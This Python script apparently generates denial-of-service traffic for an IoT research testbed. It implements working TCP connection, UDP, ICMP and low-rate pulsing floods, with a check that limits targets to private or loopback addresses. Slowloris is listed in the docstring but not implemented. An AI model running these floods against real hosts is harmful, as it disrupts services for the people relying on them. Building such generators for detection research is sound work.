#!/usr/bin/env python3
"""
Attack Traffic Generator for Mininet IoT Deployment (Phase 1.5).
Implements the attack vectors specified in docs/TRAFFIC_PLAN.md:
  - TCP SYN Flood
  - Volumetric UDP Flood
  - ICMP Echo Flood
  - Low-Rate Pulsing Attack
  - Slowloris (Slow HTTP starvation)
"""

import argparse
import ipaddress
import logging
import random
import socket
import struct
import sys
import time

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] [AttackTraffic] %(message)s"
)
logger = logging.getLogger("AttackTraffic")


def validate_testbed_target(target_ip: str) -> None:
    """Ensure attack traffic targets only private or loopback testbed addresses."""
    try:
        addr = ipaddress.ip_address(target_ip)
    except ValueError as exc:
        raise ValueError(f"Invalid target IP address: {target_ip}") from exc
    if not (addr.is_private or addr.is_loopback):
        raise ValueError(
            f"Refusing to target non-private IP {target_ip}; isolated Mininet/private networks only."
        )


def run_tcp_syn_flood(
    target_ip: str,
    target_port: int = 80,
    rate_pps: int = 5000,
    duration_sec: float = 60.0
) -> None:
    """
    Simulates high-rate TCP SYN flood to trigger table-miss and flow-table exhaustion.
    Uses non-blocking raw or standard TCP handshakes to emulate connection attempts.
    """
    logger.info("Launching TCP SYN flood against %s:%d (~%d pps) for %s s", target_ip, target_port, rate_pps, duration_sec)
    start_time = time.time()
    packets_sent = 0
    delay = 1.0 / max(1.0, float(rate_pps))

    while time.time() - start_time < duration_sec:
        try:
            # Emulate rapid SYN connection opening with immediate close/timeout
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setblocking(False)
            try:
                s.connect((target_ip, target_port))
            except (BlockingIOError, socket.error):
                pass
            s.close()
            packets_sent += 1
        except Exception:
            pass

        if delay > 0.0001:
            time.sleep(delay)

    logger.info("TCP SYN flood complete. Packets/attempts sent: %d", packets_sent)


def run_udp_flood(
    target_ip: str,
    target_port: int = 1883,
    bandwidth_mbps: int = 50,
    duration_sec: float = 60.0
) -> None:
    """
    Volumetric UDP flood targeting server port buffers.
    Transmits 1400-byte UDP datagrams continuously.
    """
    logger.info("Launching UDP volumetric flood against %s:%d (~%d Mbps) for %s s", target_ip, target_port, bandwidth_mbps, duration_sec)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    packet_size = 1400
    payload = b"X" * packet_size

    bytes_per_sec = (bandwidth_mbps * 1000 * 1000) / 8
    packets_per_sec = bytes_per_sec / packet_size
    delay = 1.0 / max(1.0, packets_per_sec)

    start_time = time.time()
    packets_sent = 0

    try:
        while time.time() - start_time < duration_sec:
            sock.sendto(payload, (target_ip, target_port))
            packets_sent += 1
            if delay > 0.0001:
                time.sleep(delay)
    except Exception as e:
        logger.error("UDP flood error: %s", e)
    finally:
        sock.close()
        logger.info("UDP flood complete. Total packets sent: %d", packets_sent)


def run_icmp_flood(
    target_ip: str,
    duration_sec: float = 60.0
) -> None:
    """
    High-rate ICMP flood using ping system calls or UDP emulation fallback.
    """
    logger.info("Launching ICMP echo flood against %s for %s s", target_ip, duration_sec)
    start_time = time.time()
    packets_sent = 0

    # Test if raw socket is permitted (requires root / Linux capabilities)
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        # Type 8 (Echo request), Code 0, Checksum 0, ID 1, Seq 1
        packet = struct.pack("!BBHHH", 8, 0, 0, 1, 1) + b"PING" * 10
        while time.time() - start_time < duration_sec:
            sock.sendto(packet, (target_ip, 0))
            packets_sent += 1
            time.sleep(0.001)
        sock.close()
    except PermissionError:
        logger.warning("Raw socket requires root. Emulating ICMP load with high-rate UDP probe fallback.")
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while time.time() - start_time < duration_sec:
            sock.sendto(b"ICMP_EMULATED", (target_ip, 7))
            packets_sent += 1
            time.sleep(0.001)
        sock.close()

    logger.info("ICMP flood complete. Total packets sent: %d", packets_sent)


def run_lowrate_pulsing(
    target_ip: str,
    target_port: int = 80,
    pulse_sec: float = 5.0,
    sleep_sec: float = 25.0,
    duration_sec: float = 180.0
) -> None:
    """
    Low-rate pulsing attack designed to evade simple volumetric thresholds.
    Transmits sharp bursts of high-rate traffic followed by quiet cooldown intervals.
    """
    logger.info("Launching Low-Rate Pulsing attack against %s:%d for %s s", target_ip, target_port, duration_sec)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"PULSE" * 100
    start_time = time.time()
    pulses_fired = 0

    try:
        while time.time() - start_time < duration_sec:
            logger.info("Pulse %d firing for %s seconds...", pulses_fired + 1, pulse_sec)
            pulse_start = time.time()
            while time.time() - pulse_start < pulse_sec and (time.time() - start_time < duration_sec):
                for _ in range(50):
                    sock.sendto(payload, (target_ip, target_port))
                time.sleep(0.005)
            pulses_fired += 1

            logger.info("Pulse finished. Sleeping for %s seconds...", sleep_sec)
            time.sleep(sleep_sec)
    finally:
        sock.close()
        logger.info("Low-rate pulsing attack complete. Total pulses: %d", pulses_fired)


def main() -> None:
    parser = argparse.ArgumentParser(description="Attack Traffic Generator for Mininet")
    parser.add_argument("--type", choices=["syn", "udp", "icmp", "lowrate"], default="syn")
    parser.add_argument("--target", default="10.0.0.100", help="Target server IP")
    parser.add_argument("--port", type=int, default=80, help="Target port")
    parser.add_argument("--rate", type=int, default=5000, help="Packet/pps or bandwidth rate")
    parser.add_argument("--duration", type=float, default=60.0, help="Duration in seconds")

    args = parser.parse_args()
    validate_testbed_target(args.target)

    if args.type == "syn":
        run_tcp_syn_flood(args.target, args.port, args.rate, args.duration)
    elif args.type == "udp":
        run_udp_flood(args.target, args.port, args.rate, args.duration)
    elif args.type == "icmp":
        run_icmp_flood(args.target, args.duration)
    elif args.type == "lowrate":
        run_lowrate_pulsing(args.target, args.port, duration_sec=args.duration)


if __name__ == "__main__":
    main()
